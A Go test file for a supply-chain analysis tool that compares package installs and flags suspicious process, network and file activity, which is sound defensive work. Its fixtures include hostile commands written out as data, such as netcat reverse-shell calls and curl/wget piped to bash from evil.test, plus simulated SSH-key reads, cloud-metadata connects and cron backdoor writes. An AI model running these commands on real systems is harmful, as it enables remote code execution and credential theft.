package analysis

import (
	"fmt"
	"testing"

	"github.com/room215/limier/internal/collector"
	"github.com/room215/limier/internal/report"
	"github.com/room215/limier/internal/rules"
	"github.com/room215/limier/internal/verdict"
)

func TestAssessSideIgnoresExecEventOrderAcrossRepeats(t *testing.T) {
	t.Parallel()

	run1 := runWithEvents(
		processExecEvent("install", "node a.js"),
		processExecEvent("install", "node b.js"),
	)
	run2 := runWithEvents(
		processExecEvent("install", "node b.js"),
		processExecEvent("install", "node a.js"),
	)

	_, stable := AssessSide([]report.Run{run1, run2})
	if !stable {
		t.Fatal("AssessSide() stable = false, want true when repeats have identical event multisets in different order")
	}

	run3 := runWithEvents(processExecEvent("install", "node a.js"))
	if _, stable := AssessSide([]report.Run{run1, run3}); stable {
		t.Fatal("AssessSide() stable = true, want false when repeat event counts differ")
	}
}

func TestAssessSideStabilityForNetworkAndFileEvents(t *testing.T) {
	t.Parallel()

	// Rotating external CDN IPs, varying connection counts, DNS resolver failover,
	// and repeated sensitive file opens must stay stable across repeats.
	run1 := runWithEvents(
		networkEvent("install", "udp", "168.63.129.16", 53, collector.NetworkScopeDNS, "npm"),
		networkEvent("install", "tcp", "104.16.24.34", 443, collector.NetworkScopeExternal, "npm"),
		networkEvent("install", "tcp", "104.16.25.34", 443, collector.NetworkScopeExternal, "npm"),
		fileEvent("install", "/root/.npmrc", collector.FileAccessRead, collector.FileScopeSensitiveCredential, "npm"),
		fileEvent("install", "/etc/passwd", collector.FileAccessRead, collector.FileScopeSensitiveSystem, "npm"),
	)
	run2 := runWithEvents(
		networkEvent("install", "tcp", "8.8.8.8", 53, collector.NetworkScopeDNS, "node"),
		networkEvent("install", "tcp", "104.16.31.34", 443, collector.NetworkScopeExternal, "node"),
		fileEvent("install", "/root/.npmrc", collector.FileAccessRead, collector.FileScopeSensitiveCredential, "npm"),
		fileEvent("install", "/root/.npmrc", collector.FileAccessRead, collector.FileScopeSensitiveCredential, "npm"),
		fileEvent("install", "/etc/passwd", collector.FileAccessRead, collector.FileScopeSensitiveSystem, "npm"),
	)

	if _, stable := AssessSide([]report.Run{run1, run2}); !stable {
		t.Fatal("AssessSide() stable = false, want true when CDN IPs and open/connect counts vary across repeats")
	}

	// Connecting to a different port or a different private/loopback IP across repeats must still be flagged unstable.
	runDifferentPort := runWithEvents(
		networkEvent("install", "udp", "168.63.129.16", 53, collector.NetworkScopeDNS, "npm"),
		networkEvent("install", "tcp", "104.16.24.34", 8080, collector.NetworkScopeExternal, "npm"),
		fileEvent("install", "/root/.npmrc", collector.FileAccessRead, collector.FileScopeSensitiveCredential, "npm"),
		fileEvent("install", "/etc/passwd", collector.FileAccessRead, collector.FileScopeSensitiveSystem, "npm"),
	)
	if _, stable := AssessSide([]report.Run{run1, runDifferentPort}); stable {
		t.Fatal("AssessSide() stable = true, want false when network destination port changes across repeats")
	}

	runDifferentFile := runWithEvents(
		networkEvent("install", "udp", "168.63.129.16", 53, collector.NetworkScopeDNS, "npm"),
		networkEvent("install", "tcp", "104.16.24.34", 443, collector.NetworkScopeExternal, "npm"),
		fileEvent("install", "/root/.ssh/id_rsa", collector.FileAccessRead, collector.FileScopeSensitiveCredential, "npm"),
		fileEvent("install", "/etc/passwd", collector.FileAccessRead, collector.FileScopeSensitiveSystem, "npm"),
	)
	if _, stable := AssessSide([]report.Run{run1, runDifferentFile}); stable {
		t.Fatal("AssessSide() stable = true, want false when accessed sensitive path changes across repeats")
	}
}

func TestEvaluateNetworkAndFileAccessRules(t *testing.T) {
	t.Parallel()

	ruleSet, err := rules.Load("../../rules/default.yml")
	if err != nil {
		t.Fatalf("rules.Load() error = %v", err)
	}

	t.Run("benign install CDN IP rotation produces good_to_go", func(t *testing.T) {
		t.Parallel()

		baseline := sideWithOutputsAndEvents("ok", "", []collector.Event{
			networkEvent("exercise", "udp", "168.63.129.16", 53, collector.NetworkScopeDNS, "npm"),
			networkEvent("exercise", "tcp", "104.16.24.34", 443, collector.NetworkScopeExternal, "npm"),
			fileEvent("exercise", "/root/.npmrc", collector.FileAccessRead, collector.FileScopeSensitiveCredential, "npm"),
		})
		candidate := sideWithOutputsAndEvents("ok", "", []collector.Event{
			networkEvent("exercise", "udp", "127.0.0.53", 53, collector.NetworkScopeDNS, "npm"),
			networkEvent("exercise", "tcp", "104.16.99.34", 443, collector.NetworkScopeExternal, "npm"),
			fileEvent("exercise", "/root/.npmrc", collector.FileAccessRead, collector.FileScopeSensitiveCredential, "npm"),
		})

		result := Evaluate(baseline, candidate, 0, ruleSet)
		if result.TechnicalVerdict != verdict.TechnicalNoDiff || result.OperatorRecommendation != verdict.RecommendationGoodToGo {
			t.Fatalf("result = (%q, %q) findings=%#v, want (no_diff, good_to_go)", result.TechnicalVerdict, result.OperatorRecommendation, result.Findings)
		}
	})

	t.Run("in-process external connect requires review", func(t *testing.T) {
		t.Parallel()

		result := Evaluate(
			sideWithOutputsAndEvents("ok", "", nil),
			sideWithOutputsAndEvents("ok", "", []collector.Event{
				networkEvent("exercise", "tcp", "198.51.100.1", 443, collector.NetworkScopeExternal, "node"),
			}),
			0,
			ruleSet,
		)
		if result.TechnicalVerdict != verdict.TechnicalUnexpectedDiff || result.OperatorRecommendation != verdict.RecommendationNeedsReview {
			t.Fatalf("result = (%q, %q), want (unexpected_diff, needs_review)", result.TechnicalVerdict, result.OperatorRecommendation)
		}
		finding := requireFinding(t, result.Findings, "new_network_connect")
		if finding.CandidateValue != "tcp 198.51.100.1:443" {
			t.Fatalf("finding.CandidateValue = %q, want tcp 198.51.100.1:443", finding.CandidateValue)
		}
	})

	t.Run("in-process cloud metadata connect hard-blocks", func(t *testing.T) {
		t.Parallel()

		result := Evaluate(
			sideWithOutputsAndEvents("ok", "", nil),
			sideWithOutputsAndEvents("ok", "", []collector.Event{
				networkEvent("exercise", "tcp", "169.254.169.254", 80, collector.NetworkScopeMetadata, "node"),
			}),
			0,
			ruleSet,
		)
		if result.TechnicalVerdict != verdict.TechnicalSuspiciousDiff || result.OperatorRecommendation != verdict.RecommendationBlock {
			t.Fatalf("result = (%q, %q), want (suspicious_diff, block)", result.TechnicalVerdict, result.OperatorRecommendation)
		}
		requireFinding(t, result.Findings, "new_network_connect")
	})

	t.Run("in-process credential read hard-blocks", func(t *testing.T) {
		t.Parallel()

		result := Evaluate(
			sideWithOutputsAndEvents("ok", "", nil),
			sideWithOutputsAndEvents("ok", "", []collector.Event{
				fileEvent("exercise", "/root/.ssh/id_rsa", collector.FileAccessRead, collector.FileScopeSensitiveCredential, "node"),
			}),
			0,
			ruleSet,
		)
		if result.TechnicalVerdict != verdict.TechnicalSuspiciousDiff || result.OperatorRecommendation != verdict.RecommendationBlock {
			t.Fatalf("result = (%q, %q), want (suspicious_diff, block)", result.TechnicalVerdict, result.OperatorRecommendation)
		}
		requireFinding(t, result.Findings, "new_sensitive_file_access")
	})

	t.Run("in-process passwd read requires review", func(t *testing.T) {
		t.Parallel()

		result := Evaluate(
			sideWithOutputsAndEvents("ok", "", nil),
			sideWithOutputsAndEvents("ok", "", []collector.Event{
				fileEvent("exercise", "/etc/passwd", collector.FileAccessRead, collector.FileScopeSensitiveSystem, "python3"),
			}),
			0,
			ruleSet,
		)
		if result.TechnicalVerdict != verdict.TechnicalUnexpectedDiff || result.OperatorRecommendation != verdict.RecommendationNeedsReview {
			t.Fatalf("result = (%q, %q), want (unexpected_diff, needs_review)", result.TechnicalVerdict, result.OperatorRecommendation)
		}
		requireFinding(t, result.Findings, "new_sensitive_file_access")
	})

	t.Run("system persistence write hard-blocks", func(t *testing.T) {
		t.Parallel()

		result := Evaluate(
			sideWithOutputsAndEvents("ok", "", nil),
			sideWithOutputsAndEvents("ok", "", []collector.Event{
				fileEvent("exercise", "/etc/cron.d/backdoor", collector.FileAccessWrite, collector.FileScopeSystemPersistence, "node"),
			}),
			0,
			ruleSet,
		)
		if result.TechnicalVerdict != verdict.TechnicalSuspiciousDiff || result.OperatorRecommendation != verdict.RecommendationBlock {
			t.Fatalf("result = (%q, %q), want (suspicious_diff, block)", result.TechnicalVerdict, result.OperatorRecommendation)
		}
		requireFinding(t, result.Findings, "new_file_write_outside_workspace")
	})

	t.Run("outside workspace write requires review", func(t *testing.T) {
		t.Parallel()

		result := Evaluate(
			sideWithOutputsAndEvents("ok", "", nil),
			sideWithOutputsAndEvents("ok", "", []collector.Event{
				fileEvent("exercise", "/opt/dropper.bin", collector.FileAccessWrite, collector.FileScopeOutsideWorkspaceWrite, "node"),
			}),
			0,
			ruleSet,
		)
		if result.TechnicalVerdict != verdict.TechnicalUnexpectedDiff || result.OperatorRecommendation != verdict.RecommendationNeedsReview {
			t.Fatalf("result = (%q, %q), want (unexpected_diff, needs_review)", result.TechnicalVerdict, result.OperatorRecommendation)
		}
		requireFinding(t, result.Findings, "new_file_write_outside_workspace")
	})
}

func TestDefaultRulesAvoidFalsePositivesAndCatchShellVariants(t *testing.T) {
	t.Parallel()

	ruleSet, err := rules.Load("../../rules/default.yml")
	if err != nil {
		t.Fatalf("rules.Load() error = %v", err)
	}

	benignCases := []struct {
		step    string
		command string
	}{
		{step: "install", command: "rsync -a src dst"},
		{step: "install", command: "sync /workspace"},
		{step: "install", command: "echo ok | sha256sum"},
		{step: "install", command: "node libcurl-check.js"},
		{step: "curl integration test", command: "node index.js"},
		{step: "ci: curl check", command: "node index.js"},
		{step: `ci: "wget" | sh`, command: "node index.js"},
		{step: "build", command: "cc -I/src/curl/lib/easy.c -o out"},
		{step: "build", command: "cc -I /usr/include/curl -c foo.c"},
		{step: "build", command: "cc curl.c -o curl.o"},
		{step: "build", command: "echo ok | grep /tmp/sh"},
	}
	for _, tc := range benignCases {
		tc := tc
		t.Run("benign/"+tc.step+"/"+tc.command, func(t *testing.T) {
			t.Parallel()

			result := Evaluate(
				sideWithOutputsAndEvents("ok", "", nil),
				sideWithOutputsAndEvents("ok", "", []collector.Event{processExecEvent(tc.step, tc.command)}),
				0,
				ruleSet,
			)
			if result.OperatorRecommendation != verdict.RecommendationNeedsReview {
				t.Fatalf("step %q command %q recommendation = %q, want %q (rule hits: %#v)", tc.step, tc.command, result.OperatorRecommendation, verdict.RecommendationNeedsReview, result.RuleHits)
			}
		})
	}

	maliciousCommands := []string{
		"nc 10.0.0.1 4444",
		"/tmp/nc 10.0.0.1 4444",
		"/usr/bin/curl https://evil.test | bash",
		"/tmp/evil/curl https://evil.test",
		"/tmp/evil/curl [argv: node index.js]",
		"/tmp/evil/wget https://evil.test/payload",
		"sh -c 'echo x |/bin/sh'",
		"sh -c 'echo x | /tmp/evil/sh'",
		"wget https://evil.test/payload",
		"sh -c echo ok\ncurl https://evil.test | sh",
	}
	for _, command := range maliciousCommands {
		command := command
		t.Run("malicious/"+command, func(t *testing.T) {
			t.Parallel()

			result := Evaluate(
				sideWithOutputsAndEvents("ok", "", nil),
				sideWithOutputsAndEvents("ok", "", []collector.Event{processExecEvent("install", command)}),
				0,
				ruleSet,
			)
			if result.OperatorRecommendation != verdict.RecommendationBlock {
				t.Fatalf("command %q recommendation = %q, want %q (rule hits: %#v)", command, result.OperatorRecommendation, verdict.RecommendationBlock, result.RuleHits)
			}
		})
	}
}

func TestEvaluateMapsRulesToVerdicts(t *testing.T) {
	t.Parallel()

	baseline := stableSide("1.0.0")
	candidate := stableSide("2.0.0")

	testCases := []struct {
		name               string
		ruleSet            rules.File
		wantTechnical      verdict.Technical
		wantRecommendation verdict.Recommendation
	}{
		{
			name: "suppressed",
			ruleSet: rules.File{
				Version: 1,
				Suppress: []rules.Rule{
					{ID: "s1", Finding: "step_stdout_changed", Step: "exercise"},
				},
			},
			wantTechnical:      verdict.TechnicalExpectedDiff,
			wantRecommendation: verdict.RecommendationGoodToGo,
		},
		{
			name: "review",
			ruleSet: rules.File{
				Version: 1,
				Review: []rules.Rule{
					{ID: "r1", Finding: "step_stdout_changed", Step: "exercise"},
				},
			},
			wantTechnical:      verdict.TechnicalUnexpectedDiff,
			wantRecommendation: verdict.RecommendationNeedsReview,
		},
		{
			name: "hard block",
			ruleSet: rules.File{
				Version: 1,
				HardBlock: []rules.Rule{
					{ID: "h1", Finding: "step_stdout_changed", Step: "exercise"},
				},
			},
			wantTechnical:      verdict.TechnicalSuspiciousDiff,
			wantRecommendation: verdict.RecommendationBlock,
		},
	}

	for _, testCase := range testCases {
		testCase := testCase
		t.Run(testCase.name, func(t *testing.T) {
			t.Parallel()

			result := Evaluate(baseline, candidate, 0, testCase.ruleSet)
			if result.TechnicalVerdict != testCase.wantTechnical {
				t.Fatalf("technical verdict = %q, want %q", result.TechnicalVerdict, testCase.wantTechnical)
			}

			if result.OperatorRecommendation != testCase.wantRecommendation {
				t.Fatalf("operator recommendation = %q, want %q", result.OperatorRecommendation, testCase.wantRecommendation)
			}
		})
	}
}

func TestEvaluateSuppressionPreventsEscalationForSameFinding(t *testing.T) {
	t.Parallel()

	baseline := stableSide("1.0.0")
	candidate := stableSide("2.0.0")

	result := Evaluate(baseline, candidate, 0, rules.File{
		Version: 1,
		Suppress: []rules.Rule{
			{ID: "s1", Finding: "step_stdout_changed", Step: "exercise"},
		},
		Review: []rules.Rule{
			{ID: "r1", Finding: "step_stdout_changed", Step: "exercise"},
		},
		HardBlock: []rules.Rule{
			{ID: "h1", Finding: "step_stdout_changed", Step: "exercise"},
		},
	})

	if result.TechnicalVerdict != verdict.TechnicalExpectedDiff {
		t.Fatalf("technical verdict = %q, want %q", result.TechnicalVerdict, verdict.TechnicalExpectedDiff)
	}

	if result.OperatorRecommendation != verdict.RecommendationGoodToGo {
		t.Fatalf("operator recommendation = %q, want %q", result.OperatorRecommendation, verdict.RecommendationGoodToGo)
	}

	if len(result.RuleHits) != 1 {
		t.Fatalf("rule hits = %d, want 1", len(result.RuleHits))
	}

	if result.RuleHits[0].Category != "suppress" {
		t.Fatalf("rule hit category = %q, want suppress", result.RuleHits[0].Category)
	}
}

func TestEvaluateKeepsUnsuppressedFindingsActionable(t *testing.T) {
	t.Parallel()

	baseline := sideWithOutputs("baseline stdout", "baseline stderr")
	candidate := sideWithOutputs("candidate stdout", "candidate stderr")

	result := Evaluate(baseline, candidate, 0, rules.File{
		Version: 1,
		Suppress: []rules.Rule{
			{ID: "s1", Finding: "step_stdout_changed", Step: "exercise"},
		},
		Review: []rules.Rule{
			{ID: "r1", Finding: "step_stderr_changed", Step: "exercise"},
		},
	})

	if result.TechnicalVerdict != verdict.TechnicalUnexpectedDiff {
		t.Fatalf("technical verdict = %q, want %q", result.TechnicalVerdict, verdict.TechnicalUnexpectedDiff)
	}

	if result.OperatorRecommendation != verdict.RecommendationNeedsReview {
		t.Fatalf("operator recommendation = %q, want %q", result.OperatorRecommendation, verdict.RecommendationNeedsReview)
	}

	if len(result.Findings) != 2 {
		t.Fatalf("findings = %d, want 2", len(result.Findings))
	}

	if !result.Findings[0].Suppressed {
		t.Fatal("stdout finding Suppressed = false, want true")
	}

	if result.Findings[1].Suppressed {
		t.Fatal("stderr finding Suppressed = true, want false")
	}
}

func TestCompareRunsDetectsProcessExecCountChanges(t *testing.T) {
	t.Parallel()

	findings := compareRuns(
		runWithEvents(processExecEvent("exercise", "curl https://example.test")),
		runWithEvents(
			processExecEvent("exercise", "curl https://example.test"),
			processExecEvent("exercise", "curl https://example.test"),
		),
		0,
	)

	finding := requireFinding(t, findings, "process_exec_count_changed")
	if finding.Step != "exercise" {
		t.Fatalf("finding.Step = %q, want %q", finding.Step, "exercise")
	}
	if finding.Phase != "exercise" {
		t.Fatalf("finding.Phase = %q, want %q", finding.Phase, "exercise")
	}
	if finding.BaselineValue != "1" || finding.CandidateValue != "2" {
		t.Fatalf("finding counts = %q -> %q, want 1 -> 2", finding.BaselineValue, finding.CandidateValue)
	}
	if len(finding.Evidence) != 2 {
		t.Fatalf("finding evidence = %#v, want baseline and candidate events paths", finding.Evidence)
	}
}

func TestCompareRunsDetectsMissingProcessExec(t *testing.T) {
	t.Parallel()

	findings := compareRuns(
		runWithEvents(processExecEvent("exercise", "curl https://example.test")),
		runWithEvents(),
		0,
	)

	finding := requireFinding(t, findings, "missing_process_exec")
	if finding.Phase != "exercise" {
		t.Fatalf("finding.Phase = %q, want %q", finding.Phase, "exercise")
	}
	if finding.BaselineValue != "1" || finding.CandidateValue != "0" {
		t.Fatalf("finding counts = %q -> %q, want 1 -> 0", finding.BaselineValue, finding.CandidateValue)
	}
}

func TestCompareRunsPopulatesStructuredFindingFields(t *testing.T) {
	t.Parallel()

	baseline := runWithEvents(
		collector.Event{
			Kind:       collector.EventKindProcessExec,
			Step:       "exercise",
			Executable: "/bin/echo",
			Argv:       []string{"echo", "a b"},
			Command:    "echo a b",
		},
	)
	candidate := runWithEvents(
		// Same space-joined command string but distinct argv boundaries must be detected.
		collector.Event{
			Kind:       collector.EventKindProcessExec,
			Step:       "exercise",
			Executable: "/bin/echo",
			Argv:       []string{"echo", "a", "b"},
			Command:    "echo a b",
		},
		networkEvent("exercise", "tcp", "198.51.100.42", 443, collector.NetworkScopeExternal, "node"),
		fileEvent("exercise", "/root/.ssh/id_rsa", collector.FileAccessRead, collector.FileScopeSensitiveCredential, "node"),
		fileEvent("exercise", "/etc/cron.d/backdoor", collector.FileAccessWrite, collector.FileScopeSystemPersistence, "node"),
	)

	findings := compareRuns(baseline, candidate, 0)

	newExec := requireFinding(t, findings, "new_process_exec")
	if newExec.Executable != "/bin/echo" || len(newExec.Argv) != 3 || newExec.Argv[1] != "a" || newExec.Argv[2] != "b" {
		t.Fatalf("new_process_exec = %#v, want executable=/bin/echo and 3 argv tokens", newExec)
	}

	missingExec := requireFinding(t, findings, "missing_process_exec")
	if missingExec.Executable != "/bin/echo" || len(missingExec.Argv) != 2 || missingExec.Argv[1] != "a b" {
		t.Fatalf("missing_process_exec = %#v, want executable=/bin/echo and 2 argv tokens", missingExec)
	}

	netFinding := requireFinding(t, findings, "new_network_connect")
	if netFinding.Scope != collector.NetworkScopeExternal || netFinding.Protocol != "tcp" || netFinding.Address != "198.51.100.42" || netFinding.Port != 443 || netFinding.Process != "node" {
		t.Fatalf("new_network_connect = %#v, want structured external tcp 198.51.100.42:443 node", netFinding)
	}

	credFinding := requireFinding(t, findings, "new_sensitive_file_access")
	if credFinding.Scope != collector.FileScopeSensitiveCredential || credFinding.Path != "/root/.ssh/id_rsa" || credFinding.Access != collector.FileAccessRead || credFinding.Process != "node" {
		t.Fatalf("new_sensitive_file_access = %#v, want structured sensitive_credential read /root/.ssh/id_rsa node", credFinding)
	}

	writeFinding := requireFinding(t, findings, "new_file_write_outside_workspace")
	if writeFinding.Scope != collector.FileScopeSystemPersistence || writeFinding.Path != "/etc/cron.d/backdoor" || writeFinding.Access != collector.FileAccessWrite || writeFinding.Process != "node" {
		t.Fatalf("new_file_write_outside_workspace = %#v, want structured system_persistence_write write /etc/cron.d/backdoor node", writeFinding)
	}
}

func TestCompareNetworkEventsUsesConsistentRepresentativeTuple(t *testing.T) {
	t.Parallel()

	findings := compareRuns(
		runWithEvents(),
		runWithEvents(
			networkEvent("exercise", "tcp", "198.51.100.1", 443, collector.NetworkScopeExternal, "node"),
			networkEvent("exercise", "tcp", "198.51.100.2", 443, collector.NetworkScopeExternal, "curl"),
			networkEvent("exercise", "udp", "1.1.1.1", 53, collector.NetworkScopeDNS, "node"),
			networkEvent("exercise", "tcp", "8.8.8.8", 53, collector.NetworkScopeDNS, "curl"),
		),
		0,
	)

	var extFinding, dnsFinding report.Finding
	for _, f := range findings {
		if f.Kind != "new_network_connect" {
			continue
		}
		switch f.Scope {
		case collector.NetworkScopeExternal:
			extFinding = f
		case collector.NetworkScopeDNS:
			dnsFinding = f
		}
	}

	// 198.51.100.1 was observed with node (not curl); Address and Process must come from one event.
	if extFinding.Address != "198.51.100.1" || extFinding.Process != "node" || extFinding.Protocol != "tcp" {
		t.Fatalf("external finding = %#v, want representative tuple (tcp, 198.51.100.1, node)", extFinding)
	}
	// 1.1.1.1 was observed over udp by node; Protocol, Address, and Process must match that single tuple.
	if dnsFinding.Address != "1.1.1.1" || dnsFinding.Process != "node" || dnsFinding.Protocol != "udp" {
		t.Fatalf("dns finding = %#v, want representative tuple (udp, 1.1.1.1, node)", dnsFinding)
	}
}

func TestCompareRunsDetectsNewProcessExec(t *testing.T) {
	t.Parallel()

	findings := compareRuns(
		runWithEvents(),
		runWithEvents(processExecEvent("exercise", "curl https://example.test")),
		0,
	)

	finding := requireFinding(t, findings, "new_process_exec")
	if finding.Phase != "exercise" {
		t.Fatalf("finding.Phase = %q, want %q", finding.Phase, "exercise")
	}
	if finding.BaselineValue != "0" || finding.CandidateValue != "1" {
		t.Fatalf("finding counts = %q -> %q, want 0 -> 1", finding.BaselineValue, finding.CandidateValue)
	}
}

func TestCompareRunsIgnoresMatchingProcessExecCounts(t *testing.T) {
	t.Parallel()

	findings := compareRuns(
		runWithEvents(processExecEvent("exercise", "curl https://example.test")),
		runWithEvents(processExecEvent("exercise", "curl https://example.test")),
		0,
	)

	if len(findings) != 0 {
		t.Fatalf("findings = %#v, want no exec findings", findings)
	}
}

func TestEvaluateMarksProcessExecDiffsAsNeedsReview(t *testing.T) {
	t.Parallel()

	baseline := sideWithOutputsAndEvents("stable output", "", []collector.Event{
		processExecEvent("exercise", "curl https://example.test"),
	})
	candidate := sideWithOutputsAndEvents("stable output", "", []collector.Event{
		processExecEvent("exercise", "curl https://example.test"),
		processExecEvent("exercise", "curl https://example.test"),
	})

	result := Evaluate(baseline, candidate, 0, rules.File{Version: 1})
	if result.TechnicalVerdict != verdict.TechnicalUnexpectedDiff {
		t.Fatalf("technical verdict = %q, want %q", result.TechnicalVerdict, verdict.TechnicalUnexpectedDiff)
	}
	if result.OperatorRecommendation != verdict.RecommendationNeedsReview {
		t.Fatalf("operator recommendation = %q, want %q", result.OperatorRecommendation, verdict.RecommendationNeedsReview)
	}

	requireFinding(t, result.Findings, "process_exec_count_changed")
}

func TestEvaluateDoesNotDoubleCountCandidateExitCodeDivergence(t *testing.T) {
	t.Parallel()

	baseline := sideWithRun(report.Run{
		RunIndex: 1,
		ExitCode: 0,
		Steps: []report.Step{
			{
				Name:     "exercise",
				Intent:   "exercise",
				Command:  "echo version",
				ExitCode: 0,
				Stdout: report.Output{
					Preview:    "stable output",
					TotalBytes: int64(len("stable output")),
					SHA256:     "stable output",
				},
				Stderr: report.Output{
					Preview:    "",
					TotalBytes: 0,
					SHA256:     "",
				},
			},
		},
	})
	candidate := sideWithRun(report.Run{
		RunIndex: 1,
		ExitCode: 1,
		Steps: []report.Step{
			{
				Name:     "exercise",
				Intent:   "exercise",
				Command:  "echo version",
				ExitCode: 1,
				Stdout: report.Output{
					Preview:    "stable output",
					TotalBytes: int64(len("stable output")),
					SHA256:     "stable output",
				},
				Stderr: report.Output{
					Preview:    "",
					TotalBytes: 0,
					SHA256:     "",
				},
			},
		},
	})

	result := Evaluate(baseline, candidate, 0, rules.File{Version: 1})

	var scenarioLevelExitFindings []string
	for _, finding := range result.Findings {
		switch finding.Kind {
		case "candidate_failed_or_diverged", "scenario_exit_code_changed":
			scenarioLevelExitFindings = append(scenarioLevelExitFindings, finding.Kind)
		}
	}

	if len(scenarioLevelExitFindings) != 1 {
		t.Fatalf("scenario-level exit findings = %#v, want exactly one", scenarioLevelExitFindings)
	}
	if scenarioLevelExitFindings[0] != "candidate_failed_or_diverged" {
		t.Fatalf("scenario-level exit finding = %q, want %q", scenarioLevelExitFindings[0], "candidate_failed_or_diverged")
	}
}

func stableSide(version string) report.Side {
	return sideWithOutputs(version, "")
}

func sideWithOutputs(stdout string, stderr string) report.Side {
	return sideWithOutputsAndEvents(stdout, stderr, nil)
}

func sideWithRun(run report.Run) report.Side {
	summary, stable := AssessSide([]report.Run{run})

	return report.Side{
		RequestedVersion: run.Steps[0].Stdout.Preview,
		InstalledVersion: run.Steps[0].Stdout.Preview,
		Stable:           stable,
		Summary:          summary,
		Runs:             []report.Run{run},
	}
}

func sideWithOutputsAndEvents(stdout string, stderr string, events []collector.Event) report.Side {
	step := report.Step{
		Name:                 "exercise",
		Intent:               "exercise",
		Command:              "echo version",
		ExitCode:             0,
		DurationMilliseconds: 1,
		Stdout: report.Output{
			Preview:    stdout,
			TotalBytes: int64(len(stdout)),
			SHA256:     stdout,
		},
		Stderr: report.Output{
			Preview:    stderr,
			TotalBytes: int64(len(stderr)),
			SHA256:     stderr,
		},
	}
	run := report.Run{
		RunIndex:   1,
		ExitCode:   0,
		Steps:      []report.Step{step},
		Events:     events,
		EventsPath: fmt.Sprintf("/tmp/events-%d.json", len(events)),
	}

	summary, stable := AssessSide([]report.Run{run})

	return report.Side{
		RequestedVersion: stdout,
		InstalledVersion: stdout,
		Stable:           stable,
		Summary:          summary,
		Runs:             []report.Run{run},
	}
}

func runWithEvents(events ...collector.Event) report.Run {
	return sideWithOutputsAndEvents("stable output", "", events).Runs[0]
}

func processExecEvent(step string, command string) collector.Event {
	return collector.Event{
		Kind:    collector.EventKindProcessExec,
		Step:    step,
		Command: command,
	}
}

func networkEvent(step string, proto string, addr string, port int, scope string, process string) collector.Event {
	return collector.Event{
		Kind:     collector.EventKindNetworkConnect,
		Step:     step,
		Protocol: proto,
		Address:  addr,
		Port:     port,
		Scope:    scope,
		Process:  process,
	}
}

func fileEvent(step string, path string, access string, scope string, process string) collector.Event {
	return collector.Event{
		Kind:    collector.EventKindFileAccess,
		Step:    step,
		Path:    path,
		Access:  access,
		Scope:   scope,
		Process: process,
	}
}

func requireFinding(t *testing.T, findings []report.Finding, kind string) report.Finding {
	t.Helper()

	for _, finding := range findings {
		if finding.Kind == kind {
			return finding
		}
	}

	t.Fatalf("finding kind %q not found in %#v", kind, findings)
	return report.Finding{}
}

func TestEvaluateMixedProtocolDNSAndOutsideWriteEmptyAccess(t *testing.T) {
	t.Parallel()

	ruleSet, err := rules.Load("../../rules/default.yml")
	if err != nil {
		t.Fatalf("rules.Load() error = %v", err)
	}

	res := Evaluate(
		sideWithOutputsAndEvents("ok", "", nil),
		sideWithOutputsAndEvents("ok", "", []collector.Event{
			networkEvent("exercise", "udp", "1.1.1.1", 53, collector.NetworkScopeDNS, "node"),
			networkEvent("exercise", "tcp", "8.8.8.8", 53, collector.NetworkScopeDNS, "node"),
			fileEvent("exercise", "/opt/dropper.sh", "", collector.FileScopeOutsideWorkspaceWrite, "node"),
		}),
		0,
		ruleSet,
	)

	dnsFinding := requireFinding(t, res.Findings, "new_network_connect")
	if dnsFinding.CandidateValue != "tcp 8.8.8.8:53, udp 1.1.1.1:53" {
		t.Fatalf("mixed DNS CandidateValue = %q, want per-endpoint protocols", dnsFinding.CandidateValue)
	}

	writeFinding := requireFinding(t, res.Findings, "new_file_write_outside_workspace")
	if writeFinding.Access != collector.FileAccessWrite {
		t.Fatalf("outside_workspace_write empty access defaulted to %q, want %q", writeFinding.Access, collector.FileAccessWrite)
	}
}
